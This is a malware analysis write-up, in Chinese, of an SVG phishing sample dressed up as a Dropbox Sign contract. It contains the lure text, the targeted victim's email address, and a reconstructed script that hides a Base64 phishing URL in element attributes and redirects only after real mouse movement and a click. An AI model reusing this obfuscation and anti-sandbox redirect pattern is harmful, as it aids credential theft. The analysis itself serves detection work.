# [sample] WebPhish_SVG_ContractESign_28a48666：定向仿冒 Dropbox Sign 合同电子签 `.pdf.svg` 钓鱼与交互门控跳转样本

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· 双扩展名 SVG 电子签章（Dropbox Sign）诱饵、DOM 属性分段混淆与交互门控重定向
* **活跃时间与地区**：2025-10-07（MalwareBazaar 首次捕获）· 面向企业收件人 `heidi.envis@quintessencegb[.]com` 实施定向鱼叉式钓鱼（到期紧迫日期标注 `22 October 2025`）· 单包离线实样（215,920 字节）
* **涉事软件与样本**：
  * **伪装品牌与文档**：**Dropbox Sign**（`www.dropbox.com/sign`、`Dropbox, Inc., 1800 Owens St Ste 200 San Francisco, CA, 94158-2533`），伪造待签合同 `[Quintessencegb]Contract_Agreement-e-SignatureRequired2025SLE395.pdf`（原始样本文件名 `Contract_Agreement-2025_3395SLE_e-SignatureRequired898841_395.pdf.svg`）
  * **恶意家族**：`SVG-ESignPhish`
  * **外域跳转域名**：`https://docsendprocurementauthentisign[.]edgarpenscabinets[.]live/OP32Y/?email=aGVpZGkuZW52aXNAcXVpbnRlc3NlbmNlZ2IuY29t`（由 13 个矢量图元属性拼装解码，并附带 Base64 编码的收件人邮箱参数）
  * **样本 SHA-256**：`28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-ESignPhish_28a486666e96_28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-ESignPhish_28a486666e96bc99.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：双扩展名 `.pdf.svg` 投递与高度定向 Dropbox Sign 卡片渲染

* **行为序列与强迫交互**：
  1. 攻击者以 `.pdf.svg` 双扩展名（`Contract_Agreement-2025_3395SLE_e-SignatureRequired898841_395.pdf.svg`）发送附件，利用收件人对 `.pdf` 合同文档的惯性认知诱使在浏览器中双击打开。
  2. 该 215 KB SVG 并不直接包含可搜索的明文 HTML `<text>` 正文，而是通过大量矢量路径（`<path>`）精绘高仿 **Dropbox Sign** 界面卡片：顶部标注品牌 Logo，蓝色横幅显示收件人用户名 `heidi.envis` 及黑色 `VIEW DOCUMENT` 按钮，下方精确列出公司专属合同文件名、收件人完整邮箱、失效倒计时日期 `22 October 2025` 与所谓备用安全码，以此构建高度可信的定向签约语境。
* **真实诱骗原话 / 界面文案**：

> **【SVG 矢量渲染的 Dropbox Sign 合同签署通知界面文案】**
> * `"Dropbox Sign / heidi.envis / A document has been sent to you for review and signature. / VIEW DOCUMENT"`（中文直译：「Dropbox Sign / heidi.envis / 已向您发送一份待审阅并签署的文件。/ 查看文档」）
> * `"Document Name: [Quintessencegb]Contract_Agreement-e-SignatureRequired2025SLE395.pdf / Recipient: heidi.envis@quintessencegb.com / Expiration Date: 22 October 2025"`（中文直译：「文档名称：[Quintessencegb]Contract_Agreement-e-SignatureRequired2025SLE395.pdf / 收件人：heidi.envis@quintessencegb.com / 过期日期：2025 年 10 月 22 日」）
> * `"Do Not Share This Email / This email contains a secure link to Dropbox. Do not share this email, the link, or access code with others. / Alternative Signing Method / Go to www.dropbox.com/sign , click on \"Access Documents,\" and enter the security code: 26E8A56C282A48A8B6A661FF1EEE3D602"`（中文直译：「请勿分享此邮件 / 本邮件包含指向 Dropbox 的安全链接。请勿与他人分享此邮件、链接或访问码。/ 备用签署方式 / 前往 www.dropbox.com/sign，点击“Access Documents”，并输入安全码：26E8A56C282A48A8B6A661FF1EEE3D602」）

![阶段 1 实景（本机实拍 · 脱机浏览器实测渲染，SHA-256 前缀 28a486666e96）：高仿 Dropbox Sign 矢量卡片，蓝色区域显示 heidi.envis 与黑色 VIEW DOCUMENT 按钮，下方含合同文件名、收件人邮箱 heidi.envis@quintessencegb.com、到期日 22 October 2025 及备用安全码声明](../../assets/samples/web/28a486666e96_offline_browser.png)

#### 阶段 2：鼠标移动 + 点击门控校验与分片 Base64 URL 拼接重定向

* **行为序列与强迫交互**：
  1. 当沙箱或自动化爬虫直接加载该 SVG 文件时，脚本不会立即触发任何跳转。
  2. 页面内嵌的 ECMAScript 绑定了双层交互门控：先监听一次 `pointermove` 事件（`{once:true}`），确认存在真实指针移动后，再注册一次 `click` 监听器（`{once:true}`）。
  3. 受害者移动鼠标并点击 `VIEW DOCUMENT` 后，函数 `VJTFWF()` 从 13 个不可见矢量图元（`<ellipse>`、`<circle>`、`<rect>`、`<path>`）的随机命名 `data-*` 属性中逐段拼接 Base64 字符串，调用封装函数 `mdzqCyaPhI()`（即 `atob`）解码得到目标前缀 `https://docsendprocurementauthentisign[.]edgarpenscabinets[.]live/OP32Y/?email=`，再拼接 Base64 编码的受害者邮箱 `aGVpZGkuZW52aXNAcXVpbnRlc3NlbmNlZ2IuY29t`。
  4. 脚本通过字符串拼接动态构造 `setTimeout` 与 `window.location.href`，在 `400–1000 ms` 的随机延时后将浏览器重定向至外部电子签钓鱼落地页（本地 SVG 载体本身不含 `<input type="password">` 表单）。
* **真实诱骗原话 / 界面文案**：本阶段由 `VIEW DOCUMENT` 按钮触发后台脚本延时跳转，无额外提示框文案。

#### 阶段 3：外部电子签 / 文档解锁凭据采集（同序列界面参照）

* **行为序列与强迫交互**：
  1. 跳转到外部钓鱼落地页后，同序列电子签或文档查阅钓鱼套件通常会显示带有预填受害者邮箱的 Adobe PDF / 云文档登录遮罩框，以“验证签名人身份以查看受保护文件”为由要求输入企业邮箱密码。
  2. 受害者提交口令后由外域后台实时回传或验证（注：本样本外域目标 `edgarpenscabinets[.]live` 落地页未包含在本地 SVG 字节中，下图为同序列电子签/PDF 解锁登录框界面参照）。
* **真实诱骗原话 / 界面文案**：本地离线 SVG 样本未包含外域落地页代码；同序列参照弹窗显示 `"ADOBE PDF — SIGN IN TO VIEW DOCUMENT"`（中文直译：「ADOBE PDF — 登录以查看文档」）。

![阶段 3 实景（同序列界面参照 · 点击查看文档后展开的电子签章/加密 PDF 解锁登录模态框）：模糊发票背景上居中弹窗提示“ADOBE PDF — SIGN IN TO VIEW DOCUMENT”，含预填邮箱栏、Password 输入框与红色 View Document 按钮](../../assets/samples/web/db7d62a6f2ef_offline_browser.png)

---

### 真实样本静态逆向与代码对抗特征

* **纯矢量轮廓绘制绕过文本检索**：整张 Dropbox Sign 通知卡片的文字全部以 `<path d="...">` 矢量笔画绘制（约 540 行路径数据），传统基于 DOM 文本关键词或正则匹配 `Dropbox Sign`、`VIEW DOCUMENT` 的静态扫描器无法直接读取页面文案。
* **13 节点 `data-*` 属性切片与双事件交互门控**：将钓鱼 URL 的 Base64 密文拆散藏入透明背景 `<ellipse>`、`<circle>`、`<rect>`、`<path>` 元素的混淆属性中，并结合随机垃圾变量、字符数组拼装 API 名及 `pointermove -> click -> random setTimeout` 反沙箱逻辑：

```xml
<ellipse id="zvLDqnKdsy" data-ZgvvSwW="aHR0cHM6" />
<circle id="ifMYxp" data-rgBQHrE="Ly9kb2Nz" />
<!-- ... 中间省略 10 个片段元素 ... -->
<path id="DdpcLeJxfP" data-MduSZZpkr="aWw9" />

<script type="text/ecmascript">
<![CDATA[
var NEXphQMzj = "IQGyOSJGjk";
// ... 垃圾混淆变量 ...
function mdzqCyaPhI(d) { return atob(d); }
var sBBEJQGj = ["add","Event","Listener"].join("");
var EtiuMe = ["set","Timeout"].join("");
var awxpdTmhb = ["l","o","c","a","t","i","o","n"].join("");
var geqZRajg = ["h","r","e","f"].join("");

DJfThyqAh[sBBEJQGj]("pointermove", function(e) {
    if (moved) return;
    moved = true;
    DJfThyqAh[sBBEJQGj]("click", function(ev) {
        if (udXVFEUAm) return;
        udXVFEUAm = true;
        VJTFWF();
        var out = mdzqCyaPhI(KkstPZnaQ); // https://docsendprocurementauthentisign.edgarpenscabinets.live/OP32Y/?email=
        var link = out + "aGVpZGkuZW52aXNAcXVpbnRlc3NlbmNlZ2IuY29t";
        (window[EtiuMe] || window.setTimeout)(function() {
            window[awxpdTmhb][geqZRajg] = link;
        }, Math.floor(Math.random()*600)+400);
    }, {once:true});
}, {once:true});
]]>
</script>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部权威网页报告链接（本档案为 MalwareBazaar 在野捕获离线样本逆向分析归档；关联母事件：[企业语音留言与DocuSign电子签SVG走私钓鱼及假MDM静默纳管](./%5B%E4%BA%8B%E4%BB%B6%5D%20%E4%BC%81%E4%B8%9A%E8%AF%AD%E9%9F%B3%E7%95%99%E8%A8%80%E4%B8%8EDocuSign%E7%94%B5%E5%AD%90%E7%AD%BESVG%E8%B5%B0%E7%A7%81%E9%92%93%E9%B1%BC%E5%8F%8A%E5%81%87MDM%E9%9D%99%E9%BB%98%E7%BA%B3%E7%AE%A1.md)）
* **真实下载样本**：
  * 样本池：`MalwareBazaar_Live`（捕获日期 `2025-10-07`）
  * SHA-256：`28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313`
  * 本地样本总库（原始压缩包）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-ESignPhish_28a486666e96_28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313.zip`
  * 本地样本总库（解包载荷）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-ESignPhish_28a486666e96bc99.svg`
  * 语料归档路径：[28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313.svg](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/28a486666e96bc99/28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313.svg) / [28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/28a486666e96bc99/28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313.zip)
